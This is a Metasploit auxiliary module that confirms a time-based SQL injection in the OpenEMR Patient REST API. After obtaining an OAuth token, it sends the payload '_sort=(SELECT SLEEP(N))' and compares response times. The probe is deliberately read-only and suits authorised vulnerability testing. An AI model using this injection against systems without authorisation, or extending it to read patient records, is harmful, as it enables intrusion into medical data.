##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Patient REST API SQL Injection (_sort, time-based)',
        'Description' => %q{
          SQL injection (CWE-89) in the OpenEMR Patient REST API prior to 8.0.0. The user-supplied
          _sort field name is used directly in the ORDER BY clause without identifier validation
          or escaping, so arbitrary SQL can be injected. This module confirms the flaw benignly
          and read-only with a time-based probe that reads and changes no data: _sort=(SELECT
          SLEEP(N)) (evaluated per row in ORDER BY) delays the response, while _sort=lname returns
          immediately. A response-time delta above the threshold confirms the injection.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-24908']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('APIBASE', [true, 'REST API base path', '/apis/default']),
        OptInt.new('SLEEP', [true, 'Seconds for the SLEEP() probe', 3]),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('OAUTHHOST', [true, 'Host used for the OAuth flow (must match site_addr_oath)', 'localhost']),
        OptString.new('PYTHON', [true, 'Python interpreter with playwright', '/home/rezwan/openemr-lab/.amender-bvenv/bin/python']),
        OptString.new('HELPER', [true, 'Path to oauth_login.py bearer helper', '/home/rezwan/openemr-lab/src/oauth_login.py']),
        OptString.new('BEARER', [false, 'Optional pre-minted OAuth token (skips the helper)', ''])
      ]
    )
  end

  SCOPE = 'openid offline_access api:oemr user/patient.read'.freeze

  def mint_bearer(scope)
    return datastore['BEARER'] unless datastore['BEARER'].to_s.empty?

    require 'open3'
    target = "http://#{datastore['OAUTHHOST']}:#{datastore['RPORT']}"
    cmd = [datastore['PYTHON'], datastore['HELPER'], '--target', target,
           '--user', datastore['USERNAME'], '--password', datastore['PASSWORD'],
           '--scope', scope, '--emit-token']
    print_status("Minting OAuth bearer as '#{datastore['USERNAME']}' via oauth_login.py...")
    begin
      token, err, status = ::Open3.capture3(*cmd)
    rescue StandardError => e
      print_error("Could not run OAuth helper: #{e.message}")
      return nil
    end
    unless status.success?
      print_error("OAuth helper failed (exit #{status.exitstatus}): #{err.to_s.strip[0, 300]}")
      return nil
    end
    token = token.to_s.strip
    if token.empty?
      print_error('OAuth helper returned an empty token')
      return nil
    end
    print_good("Bearer minted (#{token.length} chars)")
    token
  end

  def timed_sort(sortval)
    t0 = Time.now.to_f
    res = send_request_cgi({
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], datastore['APIBASE'], 'api/patient'),
      'headers' => { 'Authorization' => "Bearer #{@bearer}" },
      'vars_get' => { '_sort' => sortval }
    }, 60)
    [Time.now.to_f - t0, res ? res.code : nil]
  end

  def run
    @bearer = mint_bearer(SCOPE)
    return if @bearer.nil?

    n = datastore['SLEEP'].to_i
    base_t, base_c = timed_sort('lname')
    inj_t, inj_c = timed_sort("(SELECT SLEEP(#{n}))")
    if base_c.nil? || inj_c.nil?
      print_error('No response from REST API (check BEARER)')
      return
    end

    delta = inj_t - base_t
    print_status(format('_sort=lname          -> %.2fs (HTTP %s)', base_t, base_c))
    print_status(format('_sort=(SELECT SLEEP(%d)) -> %.2fs (HTTP %s)', n, inj_t, inj_c))
    print_status(format('delta = %.2fs (threshold >= %ds)', delta, n))

    if delta >= n
      print_good("CVE-2026-24908 confirmed - injected SLEEP(#{n}) delayed the response by " \
                 "#{format('%.1f', delta)}s (unescaped _sort reaches ORDER BY). No data read or changed.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'Patient REST API _sort SQL injection (time-based)')
    else
      print_error('Not confirmed (no significant time delta)')
    end
  end
end
